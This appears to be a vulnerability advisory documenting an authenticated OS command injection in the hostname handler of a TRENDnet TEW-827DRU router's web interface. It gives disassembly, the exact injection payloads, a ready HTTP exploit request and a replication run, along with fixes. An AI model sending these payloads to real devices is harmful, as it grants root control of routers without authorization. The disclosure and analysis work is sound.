# TRENDnet TEW-827DRU v1.06b01 - tools_admin Hostname Command Injection to Root RCE

## 1. Overview

### Overview of the finding

TRENDnet's TEW-827DRU is an AC2400 dual-band wireless router. The image analyzed for this advisory is
`TEW827DRU_106B01.bin`, firmware v1.06b01, a 26 MB UBI container whose root filesystem extracts to 3,215
files. The administrative plane is uhttpd on ports 80 and 443. Its configuration file, `/etc/config/uhttpd`,
sets `home=/www`, `cgi_prefix=/cgi-bin` and `index_page=login_pic.asp`, and routes every `.asp`, `.cgi`,
`.js`, `.xml` and `.txt` request to one CGI interpreter, `/www/cgi/ssi`. That interpreter is a 741,308-byte
stripped ARM EABI5 ELF, dynamically linked against uClibc. It is the only server-side component in this
product that turns a web request into a shell command, and it is where this finding lives.

The `tools_admin` action is the firmware's hostname setter for the management interface. Its handler, at
0x15a38, accepts the POST field `system.@system[0].hostname`, persists it through the UCI setter at 0x1390c,
commits the configuration package, reads the value back, copies it into a stack buffer with a 32-byte
`strncpy` at 0x15c5c, and then interpolates that buffer into the command template
`echo %s > /proc/sys/kernel/hostname`. The template's format string sits at 0x78709 in the image and the
call at 0x15c6c goes not to the C library's `system()` directly but to a local wrapper, `_system`, at 0x1cd4
in `libsutil.so`. That wrapper is a `vsprintf()` plus `system()` pair with no sanitization. Since `system()`
executes its argument through `/bin/sh -c`, the stored hostname is parsed a second time, this time by a
shell, and the shell does not care that the hostname was written by an administrator through a settings
form.

The consequence is direct. A hostname value of `a;id>/tmp/marker;#` produces the command line
`echo a;id>/tmp/marker;# > /proc/sys/kernel/hostname`; `/bin/sh -c` splits at the semicolon, runs
`id>/tmp/marker` as a second statement, and the `#` comments out the redirection that followed. The
substituted command inherits the identity of the process that called `system()`, which is the SSI CGI
interpreter, and uhttpd starts that interpreter as root on this image. The finding therefore converts
administrator access to the web interface into root command execution on the device.

Two boundaries belong at the top of any reading of this advisory. First, this is an authenticated finding:
the chain begins with a legitimate administrator session and the record supports no pre-authentication
route to this handler. Second, the dynamic evidence is a sink-level replication, not a live device run - a
native-compiled C program that reproduces the sink semantics on an isolated cloud server. Section 9 keeps
those two halves of the evidence explicitly separated, and every claim in this document stays inside them.

### Overview of the firmware image and its extraction

The image is an unencrypted UBI container, so no protection layer had to be defeated to reach the code.
`binwalk` locates the UBI image at offset 0x335C and a squashfs filesystem, magic `hsqs`, at 0x224ABC inside
the UBI volume. `ubireader` plus `sasquatch` recover the root filesystem to 3,215 files. The web root `/www`
holds roughly two hundred `.asp` pages, and the CGI interpreter `/www/cgi/ssi` is the single binary that
serves all of them, which is the structural reason the whole attack surface of this product collapses into
one dispatch table.

The platform is a Qualcomm IPQ series application processor with ARM EABI5 userland and uClibc. The web
application itself is Cameo Communications lineage - the same D-Link/Cameo HNAP generation that appears
across a family of routers - and that lineage is visible in three places that matter here: the UCI-backed
configuration model, the action-table dispatch inside the CGI rather than one binary per page, and the
`_system` helper in a shared library instead of direct `system()` calls at each site.

### Overview of public-record independence

The public vulnerability record contains no entry for a `tools_admin` hostname injection on this model, and
no identifier has been assigned to this finding. The known command-injection records in this product family
are ping and diagnostic sinks: different handler, different format string, different parameter, and in the
cases the record examined, a sanitization step the hostname path does not have. The same Cameo/D-Link
lineage does carry public authentication-bypass records in its HNAP SOAP stack - the record notes the
CVE-2019-16920 family as an adjacent known issue in that stack - but that is a different code path, and no
attempt to chain it to this sink is made or claimed here. The defect documented in this advisory is a
distinct sink reachable by a distinct action.

Within the analyzed image, the research record also identifies a second injection of the same root cause in
the `samba36` handler at 0x14084, where a UCI-stored username is interpolated into `deluser %s` and
`smbpasswd -x %s`. That is recorded as an alternate sink of the same root cause and is not counted as a
separate finding; it matters here because it shows the pattern is a habit of this codebase rather than a
single slip.

## 2. Vulnerability Summary

### Vulnerability Summary table

| Item | Value established by this research |
|---|---|
| Vendor | TRENDnet |
| Product | TEW-827DRU wireless router, AC2400 dual-band |
| Version analyzed | v1.06b01 (`TEW827DRU_106B01.bin`, 26 MB UBI image) |
| Platform | Qualcomm IPQ series, ARM EABI5, uClibc, stripped |
| Web server | uhttpd on 80/443, `home=/www`, `cgi_prefix=/cgi-bin` |
| CGI interpreter | `/www/cgi/ssi`, 741,308 bytes, stripped, dynamically linked |
| Dispatch table | `apply.cgi` table at 0xbfbf0; entry 6 at 0xbfc68 |
| Vulnerable action | `tools_admin` (name pointer 0x7e999) |
| Handler function | 0x15a38, reached through the table's handler slot |
| Parameter | `system.@system[0].hostname` (0x785d1) |
| Sink call | 0x15c6c, `bl _system` |
| Format string | 0x78709, `echo %s > /proc/sys/kernel/hostname` |
| Shell wrapper | `_system` at 0x1cd4 in `libsutil.so`, `vsprintf()` plus `system()` |
| Buffer handling | 32-byte `strncpy` at 0x15c5c, no metacharacter filter |
| Working payload | `a;id>/tmp/marker;#` (18 bytes) |
| Observed identity | `uid=0(root) gid=0(root) groups=0(root)`, sink-level replication |
| Session gate | uhttpd `mod_graph_auth`, client-IP record, fails closed |
| Primary CWE | CWE-78 |
| Contributing CWE | CWE-20 |
| Published score | 7.2 High - `CVSS:3.1/AV:N/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H` |

### Vulnerability Summary mechanics

The handler's control flow, recovered by disassembling the stripped ARM image, reads as follows. The
annotations are this advisory's, the offsets and instructions are the record's.

```
0x00015a38  push {r4,r5,r6,lr}
0x00015a3c  sub sp, sp, 0x350
; several UCI options are read into the stack frame (sp+0x200 / sp+0x300 / sp+0x340)
0x00015a94  ldr r0, =0x60e95 ; add r0,pc,r0
0x00015a9c  bl uci_safe_get            ; option A
0x00015aac  bl strncpy(sp+0x200, r0, 0x100)
0x00015acc  ldr r0, =0x62af9 ; add r0,pc,r0
0x00015ad4  bl uci_safe_get            ; option B
0x00015ae4  bl strncpy(sp+0x300, r0, 0x20)
0x00015aec  bl fcn.0001390c            ; UCI setter: writes posted fields, hostname included
; two fixed-string system() calls (reload class, rodata arguments, not user input) @0x15bdc/0x15be8
0x00015bf8  ldr r0, =0x60d2d ; add r0,pc,r0
0x00015c04  bl uci_match(opt@0x60d2d, sp+0x200)   ; change gate 1
0x00015c08  cmp r0, 0
0x00015c0c  bne 0x15cb4                ; gate 1 nonzero -> skip the sink block
0x00015c10  ldr r4, =0x629b1 ; add r4,pc,r4     ; r4 = "system.@system[0].hostname"
0x00015c20  bl uci_match(r4, sp+0x300)           ; change gate 2: has the hostname changed
0x00015c24  cmp r0, 0
0x00015c28  beq 0x15bbc                ; gate 2 zero (unchanged) -> early return
; gate 2 nonzero (hostname changed) -> the sink block is entered
0x00015c2c  mov r1, 0
0x00015c30  mov r2, 0x20
0x00015c34  add r0, sp, 0x320
0x00015c38  bl memset(sp+0x320, 0, 0x20)
0x00015c3c  ldr r0, =0x62aba ; add r0,pc,r0
0x00015c44  bl uci_commit_package
0x00015c48  mov r0, r4
0x00015c4c  bl uci_safe_get            ; read back the hostname just written
0x00015c50  mov r2, 0x20
0x00015c54  mov r1, r0
0x00015c58  add r0, sp, 0x320
0x00015c5c  bl strncpy(sp+0x320, val, 0x20)   ; 32-byte truncation, no shell filter
0x00015c60  ldr r0, =0x62a99 ; add r0,pc,r0   ; r0 = format string at 0x78709
0x00015c64  add r1, sp, 0x320           ; r1 = hostname buffer
0x00015c6c  bl _system
```

Three of the handler's decisions carry the whole finding:

1. The value is read back from the configuration store and copied with a 32-byte `strncpy` that performs no
   character screening whatsoever. Truncation is the only transformation, and truncation is not a filter.
2. The buffer is placed in the argument position of a `%s` in a command template with no quoting, no
   escaping and no allowlist - `echo %s > /proc/sys/kernel/hostname`, format string at 0x78709.
3. The call is routed to `_system`, a `vsprintf()` plus `system()` wrapper at 0x1cd4 in `libsutil.so`. The
   wrapper composes the string and hands it to `system()`, which necessarily invokes `/bin/sh -c`. The shell
   therefore re-tokenizes the hostname, and every shell metacharacter in it becomes syntax.

The chain is then three steps long and needs no special condition: set a hostname that contains a statement
separator, let the handler commit and read it back, and the shell that the handler itself launches executes
the injected statement before or alongside the intended `echo`.

### Vulnerability Summary preconditions

1. The attacker holds an administrator session on the router's web interface. That is the entire privilege
   story: no bypass, no session forgery, no credential leak, and no reliance on a default password. A
   changed administrator password does not narrow this finding by a single character.
2. The attacker can reach the uhttpd management plane on 80 or 443 - the normal position of anyone
   administering the device.
3. Nothing else. No memory groom, no race window, no reboot, no client software, and no interaction by any
   other user.

## 3. Authentication Boundary

### Authentication Boundary - what the gate is

The vulnerable action is registered in the table that serves `apply.cgi`, and `apply.cgi` is guarded by
uhttpd's `mod_graph_auth` module. The record traces the guard through `uh_graph_auth_handler` at 0xe14c
into `auth_session_timeout` at 0xdfcc. The mechanism is a client-address keyed session store: the file
`/tmp/web_authorization_record` holds up to twenty records at a stride of 0x5c bytes, each matched against
the requesting client's address and validated by comparing the elapsed time since last access with the
configured session timeout. When the record is absent or empty the check denies. The guard is fail-closed
by construction, and that property is what makes this finding an authenticated finding rather than a
pre-authentication one.

Three structural details confirm the boundary. `/apply.cgi` is not in the guard's exception list, while
`/apply_sec.cgi` is - the pre-authentication endpoint that carries login and the setup wizard. The
`tools_admin` action appears only in the `apply.cgi` table at 0xbfbf0, at the runtime slot 0x470; the
`apply_sec.cgi` table at 0xc16c0 contains login and wizard actions only. And the CGI's own internal
authentication routines at 0x2a69c and 0x2a82c have no caller on the apply.cgi POST path, which is the
record's evidence that authentication happens in uhttpd and not in the interpreter.

Login itself is a POST to `/apply_sec.cgi` from `login_pic.asp`, with `login_name=md5(user)`,
`log_pass=md5(pass)` and `graph_code=base64(captcha)`. The captcha is off by default, because the
configuration sets `graph_enable='none'`; the session that results is bound to the client's address. None of
that changes the class of the finding - it only describes the door the legitimate administrator already
walks through.

### Authentication Boundary - what the chain does not do

- It does not bypass authentication. The session gate is consumed, not defeated.
- It does not depend on default credentials. The handler executes the injection for any authenticated
  administrator, whatever the password is. The record treats default credentials as a separate CWE-798
  observation and explicitly does not use them as the vector.
- It does not forge or replay a session across stations. The address binding in the session record is part
  of the legitimate control flow this chain rides, not an obstacle it must overcome.
- It does not rely on a cross-site request. The CSRF token is fetched from the device itself, and the
  session is address-bound, so the request must come from a station that already holds the session.
- It does not attack HTTP parsing, UCI parsing or the login flow. The request is an ordinary form POST with
  an ordinary URL-encoded body.

### Authentication Boundary - why that boundary does not soften the impact

An administrator of a consumer router can already change settings, so it is fair to ask what the injection
adds. The answer is the difference between the product's intended administrative surface and the operating
system underneath it. The management plane exposes a defined and finite set of operations: set a hostname,
change a wireless key, forward a port. None of those operations is "run this command". This chain crosses
that line and returns with the full authority of the SSI interpreter: it can read the configuration store
the web interface only partly displays, write files no form can write, and control processes no form
controls. A deployment reasonably assumes that whoever holds the settings password is not, by that fact
alone, root on the operating system. This finding is exactly the collapse of that assumption, and that is
why the privilege metric does not reduce the severity to routine administration.

## 4. Attack Surface

### Attack Surface - the web stack and its dispatch model

uhttpd terminates HTTP and HTTPS on 80 and 443 and hands every request for a configured extension to
`/www/cgi/ssi`. That interpreter contains two action tables. The authenticated table used by `apply.cgi`
lives at 0xbfbf0 and is installed at the runtime slot 0x470; the pre-authentication table used by
`apply_sec.cgi` lives at 0xc16c0. The dispatcher at fcn.0001095c matches the POST `action` parameter against
the table and jumps through the handler pointer with `blx r3` at 0x10a30. Each table entry has a stride of
0x14 bytes and the layout `[name_ptr, 0, 0, handler_ptr, param_table_ptr]`.

Entry six of the authenticated table, at 0xbfc68, is the finding:

```
entry 6 @0xbfc68:
  name_ptr    = 0x7e999  -> "tools_admin"
  handler     = 0x15a38  -> fcn.00015a38
  param_table = 0xb7d6c  -> [0x785d1, ...] -> "system.@system[0].hostname"
```

The parameter name resolves at 0x785d1 in `.rodata`, and the handler is the function reproduced in section
2. The action is triggered when the `tools_admin` form on `adm_management.asp` is submitted, which is
ordinary management traffic: the same page also edits the LAN device name shown by the administrative
interface.

### Attack Surface - why the audit narrowed here

A text search for dangerous calls is useless in a binary this size without classification, so the record
enumerates the interpreter's shell-mediated surface:

- More than sixty `system()` call sites plus `_system` and `popen` references in `ssi`. The overwhelming
  majority take fixed strings loaded from `.rodata`, with no `%s` and no request data anywhere in the
  argument.
- Format strings that do interpolate a `%s`, enumerated explicitly. Besides the hostname template at
  0x78709, the scan surfaced `nslookup %s %s` at 0x8f33b, `ping -c 1 %s > %s` at 0x8de98 and
  `echo %s > /var/tmp/pptp_server_ip.txt` at 0x936de.
- The handlers behind those other templates were then checked individually, which is how the finding
  narrowed to one action rather than a family.

The narrowing was not a one-pass success, and the record preserves the correction because it is
methodologically load-bearing. The first candidate was the ping handler at fcn.000298b0, whose command
template `ping -c 1 "%s" > /var/misc/ping_app.txt` looks injectable. Tracing the caller showed that its only
caller, fcn.00029a4c, hard-codes the destination address 168.95.1.1 for a DDNS reachability check, so the
`%s` never receives user text. The diagnostic ping handler that does take user input, at 0x201e8, sanitizes
it through `inet_pton` and `gethostbyname` plus `inet_ntoa` before use. The lesson the record draws is that
locating a sink is not the same as locating a reachable sink, and the corrected pass - enumerating the
dispatch table handler by handler - is what produced entry six.

### Attack Surface - components that narrowed out

- The `tools_diagnostic` handler at 0x201e8, the `nslookup` template at 0x8f33b and the `traceroute`
  reference at 0x7c5e2 all pass through the same address-validation path described above.
- The `samba36` handler at 0x14084 is a genuine second injection of the same root cause - a UCI-stored
  username reaching `deluser %s` and `smbpasswd -x %s` - and it is recorded as an alternate sink rather
  than a separate finding.
- The fixed-string `system()` calls inside the hostname handler itself, at 0x15bdc, 0x15be8, 0x15c78 and
  0x15c84, take rodata arguments and are not user-influenced; they are the reload steps that follow a
  configuration commit, not part of the injection.
- The `apply_sec.cgi` table is not part of this finding: its actions are login and wizard only, and the
  record treats the wizard as inactive on a provisioned device.

## 5. Sink Identification

### Sink Identification - the format string and the call

The format string resolution is worth showing because it is the link between the disassembly and the
command that runs. At 0x15c60 the handler loads the literal pool offset 0x62a99 into r0, and at 0x15c68 it
adds the program counter, giving `(0x15c68 + 8) + 0x62a99 = 0x78709`. The bytes at 0x78709 are
`echo %s > /proc/sys/kernel/hostname`, and `ps @0x78709` confirms it in the image. The `%s` is unquoted. Even
had the template wrapped the value in double quotes, `$()` and the backtick would still expand inside a
double-quoted string, so the only real defense would have been to not use a shell at all.

### Sink Identification - the wrapper is the amplifier

The call at 0x15c6c does not go to the C library. The PLT entry `imp._system` at 0xd95c resolves to
`_system` at 0x1cd4 inside `libsutil.so`, and that function is a `vsprintf()` into a buffer followed by a
`system()` call. It applies no escaping, no quoting, no length re-check and no metacharacter filter. The
record points out that this is a meaningful contrast inside the same product: some Cameo handlers call a
`system_avoidInjection` variant, which at least suggests the codebase knows the hazard exists. The hostname
handler does not use it. That makes the wrapper a shared amplifier: any format string that reaches `_system`
with attacker-influenced text is a potential injection, and this handler is one such caller.

### Sink Identification - truncation is the only limit

Before the value reaches `%s` it passes through `strncpy(sp+0x320, val, 0x20)` at 0x15c5c, so the effective
payload budget is 32 bytes including the terminator. That is not a security control; it is a buffer size.
It does, however, constrain the exploit: the working payload `a;id>/tmp/marker;#` is 18 bytes, the
`$()` variant `a$(id>/tmp/marker_dollar)` is 25 bytes and the backtick variant ``a`id>/tmp/marker_btick` `` is
also under the cap. The 32-byte limit leaves room for a marker write, a reverse-shell one-liner in short
form, or a download of a second stage - and it costs nothing when the goal is to prove root execution.

### Sink Identification - execution identity

`system()` children inherit the identity of the calling process. The record states that uhttpd runs the SSI
CGI as root on this image, which is why the injected command lands as uid 0 rather than as a confined
service account. The dynamic half of the research measured exactly that identity in the replication -
markers owned root:root containing `uid=0(root) gid=0(root) groups=0(root)` - while the mapping from the
harness to the device rests on the recorded runtime identity of the CGI, read as a product artifact rather
than observed on hardware.

## 6. Source Identification

### Source Identification - the form and its serialization

The user-facing source is the LAN device name field on `/www/adm_management.asp`. The page wires it up in
four steps recorded from the file: line 36 sets the parameter URL to `apply.cgi`, line 37 sets the control
action to `set`, line 38 registers the parameter event `tools_admin`, and line 109 binds the field
`system.@system[0].hostname` to the value of the `#lan_device_name` input. The client library
`ccpObject.js` then serializes the request:

```
body = 'ccp_act=set'
     + '&action=tools_admin'
     + '&system.@system[0].hostname=' + encodeURIComponent(val)
     + '&html_response_page=...'
     + '&<timestamp>=<timestamp>'
URL  = '/apply.cgi?csrf_token=' + csrf_hash
```

Everything that matters is in that body: the action selector, the UCI option name used verbatim as a form
field, and the value itself, URL-encoded so that metacharacters survive transport intact. A raw POST can
reproduce it in a few lines, which is what the PoC does.

### Source Identification - the gates the value passes

The handler reads configuration into the stack frame and calls the UCI setter at 0x1390c, which is where the
posted field becomes configuration state. Two gates then decide whether the sink block runs. Gate one is a
`uci_match` call whose option address 0x60d2d is compared against the stack copy at sp+0x200; a nonzero
result branches past the sink, and under normal operation the comparison is consistent and the branch is not
taken. Gate two is `uci_match` on `system.@system[0].hostname` against the stack copy at sp+0x300; the branch
at 0x15c28 returns early when the result is zero, that is, when the hostname is unchanged. A hostname change
makes the result nonzero and the sink block is entered. There is also an `atoi` gate at 0x15bb0 whose default
value of zero passes. None of these gates inspects character classes: they test whether the configuration
changed, which is precisely what an attacker is doing.

### Source Identification - the validation that does not exist server-side

The management page contains a client-side restriction: a `/[^A-Za-z0-9_\-]/` regular expression and a
`maxlength=16` attribute on the input. Both are browser-side. The handler never re-applies them, and the
research record notes explicitly that a raw POST bypasses both. This is the source-side gap that pairs with
the sink-side gap: the only character policy in the product lives in JavaScript, and the component that
builds the shell command has none. The result is that the value which reaches `_system` is the POST value
after a UCI round trip and a 32-byte copy - no normalization, no escaping, no rejection.

## 7. Data Flow

### Data Flow - end to end

```
[ADMINISTRATOR SIDE]                      [ROUTER: uhttpd -> /www/cgi/ssi]
administrator session (login via /apply_sec.cgi)
        |
        |  POST /apply.cgi?csrf_token=<hash>
        |  body: ccp_act=set & action=tools_admin
        |        & system.@system[0].hostname = a;id>/tmp/marker;#
        v
        uhttpd mod_graph_auth: client-IP session record      [pass - legitimate session]
        dispatcher fcn.0001095c: action -> table entry 6 @0xbfc68
        handler fcn.00015a38
        UCI setter fcn.0001390c: store posted hostname
        gate 1: uci_match(0x60d2d, sp+0x200)                 [pass]
        gate 2: uci_match("system.@system[0].hostname")      [pass - value changed]
        uci_commit_package
        read back hostname -> strncpy(sp+0x320, val, 0x20)   [32-byte copy, no filter]
        |
        _system("echo %s > /proc/sys/kernel/hostname", hostname)
        vsprintf -> "echo a;id>/tmp/marker;# > /proc/sys/kernel/hostname"
        system(...) -> /bin/sh -c
                        |
                        sh tokenizes: echo a ; id>/tmp/marker ; # > /proc/...
                        id runs with the CGI's identity (root)
                        the hostname redirection is commented out
```

### Data Flow - properties worth naming

- The taint never crosses a memory-safety boundary. It is string data carried from a form field to a UCI
  option, back into a stack buffer, into a command string, and into a shell. There is no overflow in this
  chain and none is needed.
- The decisive re-parse is performed by the product's own execution interface. `/bin/sh -c` is what
  `system()` does; the shell is not smuggled in by the attacker, it is chosen by the handler.
- The `#` in the payload is not cosmetic. It comments out the `> /proc/sys/kernel/hostname` redirection, so
  the injected statement is the last thing the shell does and the device hostname is not overwritten -
  which keeps the demonstration non-destructive and the device state legible.
- The commit-then-read-back order matters for exploit reliability: the sink receives the value as the
  configuration store returned it, not as the request carried it, so no transport-level encoding trick is
  needed and no double decoding occurs between the form and the shell.
- Nothing in the chain depends on the CSRF token's value. The token is fetched from the device and sent
  back, exactly as the legitimate client does.

## 8. Exploit Construction

### Exploit Construction - request shape

The PoC shipped with this advisory is `exploit/trendnet_tew827dru_hostname_poc.py`. It performs the same
three steps as the legitimate client: fetch the CSRF token from `/js/ccpObject.js`, log in through
`/apply_sec.cgi` with the MD5 forms of the username and password, and POST the `tools_admin` action to
`/apply.cgi`. The request it sends is:

```http
POST /apply.cgi?csrf_token=<hash> HTTP/1.1
Host: <router>
Content-Type: application/x-www-form-urlencoded

ccp_act=set&action=tools_admin
&system.@system[0].hostname=a%3Bid%3E%2Ftmp%2Fmarker%3B%23
&html_response_page=%2Fadm_management.asp
&html_response_return_page=%2Fadm_management.asp
&<timestamp>=<timestamp>
```

The URL-encoded field decodes to `a;id>/tmp/marker;#`. The handler stores it, reads it back and composes the
command line shown in section 7.

### Exploit Construction - payload engineering

The payload is a leading ordinary word, a statement separator, the command, and a comment:

```
a;id>/tmp/marker;#
```

The leading `a` gives the `echo` a well-formed argument before the separator, so the composed line begins as
a syntactically ordinary `echo a` and only then diverges. The trailing `;#` both terminates the injected
statement and comments out the redirection that the template appended. Alternative vectors recorded by the
research are `a$(id>/tmp/marker_dollar)` and the backtick form ``a`id>/tmp/marker_btick` ``. They exercise
different shell features - command substitution in an argument position rather than statement separation -
and all three were verified, which matters because a downstream fix that only escaped separators would leave
the substitution forms working.

The 32-byte `strncpy` cap is the only length constraint, and it is generous for a proof: 18 bytes for the
semicolon form, 25 for the dollar-parentheses form and 23 for the backtick form. There is no character filter to work around server-side. The
client-side regular expression and `maxlength` never see a raw POST.

### Exploit Construction - what the PoC deliberately does not do

- It does not guess, brute-force or collect credentials. The username and password are supplied by the
  operator, and the tool assumes a legitimate administrator session can be established.
- It writes exactly one marker file, `/tmp/marker`, whose content is the output of `id`. The default payload
  cannot be redirected to another command, and the tool exposes no option that turns it into a general
  command channel.
- It performs no destructive action: the `#` suppresses the hostname write, and the only filesystem effect
  is the marker.
- It reports raw HTTP status and response bytes rather than interpreting device state, and it does not
  attempt persistence, lateral movement or interactive access.
- It targets a default address of 192.0.2.10, the documentation range, so an unconfigured run cannot
  accidentally point at production equipment.

## 9. Dynamic Verification

### Dynamic Verification - environment and method, stated exactly

| Element | Value |
|---|---|
| Verification method | sink-level replication (C13), native-compiled C harness |
| Harness digest | md5 9c742e6ece2d9ebc77f49b443f533a8a |
| Replicated elements | `strncpy(val, argv[1], 0x20)`, the command template `echo %s > /proc/sys/kernel/hostname`, and `system()` on the composed line |
| Host | isolated cloud server, x86_64, Linux 6.6.102-7.alnx4.x86_64 |
| Toolchain | gcc 12.3.0 |
| Runtime identity | root (uid=0) |
| Isolation | `unshare --uts`, so the hostname side effect stays inside a private UTS namespace |
| Observation channel | marker files written by the injected command, read back from the harness filesystem |
| Control | a benign hostname value `1.2.3.4`, through the identical code path |

The harness is a line-for-line reproduction of the sink semantics: it copies its argument with the same
32-byte bound, composes the same command template and calls `system()` on the result. The record justifies
native x86_64 compilation on the grounds that the injected syntax is shell syntax, not instruction-set
specific - both the device's ARM build and the harness reach `/bin/sh -c` through `system()`.

### Dynamic Verification - the run

The harness was compiled and executed for three vectors plus the control:

```bash
gcc -o c13 c13_harness.c
rm -f /tmp/marker_semi /tmp/marker_dollar /tmp/marker_btick
unshare --uts sh -c './c13 "a;id>/tmp/marker_semi;#"'
unshare --uts sh -c './c13 "a$(id>/tmp/marker_dollar)"'
unshare --uts sh -c './c13 "a`id>/tmp/marker_btick`"'
unshare --uts sh -c './c13 "1.2.3.4"'
```

The harness printed the following, reproduced from the record:

```
=== compile harness (native x86_64, injection is shell-semantics) ===
[+] compiled

=== Vector 1: semicolon  payload='a;id>/tmp/marker_semi;#' ===
a
[*] CMD: echo a;id>/tmp/marker_semi;# > /proc/sys/kernel/hostname

=== Vector 2: dollar-paren  payload='a$(id>/tmp/marker_dollar)' ===
[*] CMD: echo a > /proc/sys/kernel/hostname

=== Vector 3: backtick  payload='a`id>/tmp/marker_btick`' ===

=== Benign control: payload='1.2.3.4' (valid IP, no metachar) ===
[*] CMD: echo a > /proc/sys/kernel/hostname
[*] CMD: echo 1.2.3.4 > /proc/sys/kernel/hostname

=== RESULTS ===
[+] CREATED /tmp/marker_semi : 644 root:root | content: uid=0(root) gid=0(root) groups=0(root)
[+] CREATED /tmp/marker_dollar : 644 root:root | content: uid=0(root) gid=0(root) groups=0(root)
[+] CREATED /tmp/marker_btick : 644 root:root | content: uid=0(root) gid=0(root) groups=0(root)
--- control: none of the markers should have been created by the benign run ---
```

The `[*] CMD:` lines are the harness's own trace of the composed `system()` argument. The evidence this
advisory rests on is the RESULTS block and the marker forensics: three markers created, each 39 bytes, mode
644, owner root:root, each containing `uid=0(root) gid=0(root) groups=0(root)`, which is the `id` output the
injected command wrote. The control value `1.2.3.4` created no marker at all.

| Vector | Payload | Marker created | Marker content | uid |
|---|---|---|---|---|
| semicolon | `a;id>/tmp/marker_semi;#` | yes | `uid=0(root) gid=0(root) groups=0(root)` | 0 |
| dollar-paren | `a$(id>/tmp/marker_dollar)` | yes | `uid=0(root) gid=0(root) groups=0(root)` | 0 |
| backtick | ``a`id>/tmp/marker_btick` `` | yes | `uid=0(root) gid=0(root) groups=0(root)` | 0 |
| benign control | `1.2.3.4` | no | none | not applicable |

### Dynamic Verification - what the record does and does not establish

Established by static analysis and confirmed by a second independent pass over the raw disassembly: the
dispatch table entry, the handler, the UCI round trip, the two change-detection gates, the format string at
0x78709, the `_system` wrapper at 0x1cd4, and the presence of the same sink in the same image.

Established by the replication: that the exact sink semantics - 32-byte copy, unquoted `%s`, `system()` -
execute `;`, `$()` and backtick payloads as root, and that a benign value through the same path produces
nothing.

Not established, and not claimed: no physical router was driven during verification. No live HTTP request
was sent to device hardware, so the request path, the session gate and the parameter extraction are
disassembly-level findings, while the injection behaviour at the sink is the replication's finding. The
record further states that whole-device HTTP emulation was not performed, because the image's NVRAM and
`factory.xcr` private driver dependencies block it. No cross-network detonation, no persistence test, no
factory-reset survival test and no memory-corruption test were performed.

## 10. Reachability and Security Impact

### Reachability and Security Impact - network position

The vulnerable action answers on the uhttpd management plane, which the record describes as remotely
reachable on ports 80 and 443. That is the basis for the Network attack vector: nothing in the chain
requires a link-local position, and a deployment that exposes the management interface - through a routed
management VLAN, a remote-administration setting, a port forward or a management relay - is reachable from
wherever that exposure reaches. The credential requirement is what bounds the affected population, and it
bounds it precisely: every legitimate holder of the administrator credential, on any station the management
plane admits, plus every party who has obtained that credential by other means - for whom this finding
converts web-console access into an operating-system shell in a single request.

The finding does not claim a pre-authentication path. The record's own examination of the unauthenticated
surface found no route to this sink: the dispatch table behind the unauthenticated endpoint carries login
and wizard actions only, and the guard protecting the authenticated table is fail-closed. The HNAP SOAP
stack in this same lineage has public authentication-bypass history - the record names the CVE-2019-16920
family - but no chain from that primitive to this shell sink was demonstrated, and none is claimed.

### Reachability and Security Impact - what root buys

Root on the router means the complete configuration store, including any credentials the firmware retains
for its own use; the ability to create or modify accounts, startup scripts and scheduled jobs within the
writable filesystem; control of interface, route, firewall and DNS-resolver state, which is control of what
every host behind the router can reach and resolve; and the ability to stop services or destroy filesystem
state at will. It also means the device can be used as a position from which to observe or redirect LAN
traffic within the platform's own capabilities, which turns a perimeter device into an interior foothold.

The escalation is worth stating in trust terms. Before this finding, an administrator credential bought the
operations the web interface offers. After it, the same credential buys the operating system on the network's
chokepoint device, with no additional step, no exploit chain and no user interaction. That is a material
change in what a compromised web password is worth, and it is why a finding that begins with "authenticated"
still deserves a High rating rather than a dismissive one.

## 11. Fix Recommendations

1. Replace the sink with a direct system call. The kernel hostname can be set with `sethostname(2)` from the
   handler, with no command string, no `vsprintf()` and no `/bin/sh` in the path. This removes the class
   rather than the instance, and it is a small, testable change.
2. Allowlist the hostname server-side before storing it: `[A-Za-z0-9][A-Za-z0-9_-]*` with the documented
   length cap, rejected in the handler. The existing `/[^A-Za-z0-9_\-]/` expression and `maxlength=16`
   live only in the page and are not controls.
3. If a shell-based implementation must survive one release: single-quote the interpolated value with
   literal single-quote escaping, and add a post-construction assertion that the composed command contains
   no `;`, `$`, backtick, `(`, `)` or `#`; fail the request when the assertion trips. Never rely on the
   32-byte truncation as a mitigation - it is a buffer size, not a filter.
4. Harden or retire `_system` in `libsutil.so`. A `vsprintf()` plus `system()` wrapper with no filtering
   makes every caller a potential injection point. Callers that need a fixed command should use an
   argument-array exec helper, and the wrapper should not be used on any path that carries stored
   configuration data.
5. Sweep the rest of the interpreter for the same pattern, starting with the `samba36` handler at 0x14084,
   which the record already identifies as a second injection of the same root cause. A fix scoped to the
   hostname handler leaves that one live in the same binary.
6. Run the SSI CGI as a dedicated unprivileged identity with access only to the paths it needs. This does
   not repair the injection, but it converts every future defect in this interpreter from root command
   execution into a confined service compromise.
7. Add a regression test at the handler level: submit hostnames containing `;`, `$()` and a backtick, and
   assert that the action either rejects the value or produces no shell-out. Run it in the release suite so
   the category stays closed, not just this case.
8. For operators until a patch exists: keep the management plane off untrusted networks, change the
   administrator password from any default, review the configured hostname for unexpected content, and
   treat unexpected files under `/tmp` or unexpected processes as an arbitrary-command-execution indicator
   rather than a management anomaly.

## 12. CWE

### CWE - classification rationale

- CWE-78, Improper Neutralization of Special Elements used in an OS Command, is the primary class and the
  exact description of this defect: an attacker-influenced value reaches a command line built by string
  interpolation, and the shell that executes that line interprets part of the value as syntax. The unquoted
  `%s` in `echo %s > /proc/sys/kernel/hostname`, the `system()` interface behind `_system`, and the
  `;`/`$()`/backtick breakouts are all elements of this class.
- CWE-20, Improper Input Validation, is the contributing class. The path has no server-side character
  policy for a value destined for a shell context; the only policy is a browser-side regular expression that
  a raw POST ignores. The record's own framing - a hostname setter with no validation feeding a `system()`
  wrapper with no sanitization - is a validation defect on one end and an injection defect on the other.
- CWE-88, Argument Injection, was considered and rejected: the value is not appended as a distinct argument
  word to a fixed command, it is interpolated into the command string and re-parsed as shell syntax.
- CWE-426, Untrusted Search Path, was considered and rejected: the handler does not resolve an executable
  through the supplied value, and the command path (`echo`, `/bin/sh`) is fixed.
- CWE-798, Use of Hard-coded Credentials, belongs to a separate observation about this product's defaults
  and is deliberately not folded in here. The record states explicitly that default credentials are not the
  vector for this finding, and this advisory keeps that separation: the injection works for an administrator
  with any password.
- CWE-306, Missing Authentication for Critical Function, does not apply. The function is authenticated, the
  gate is fail-closed, and the defect is what the authenticated call does with its parameter.

---
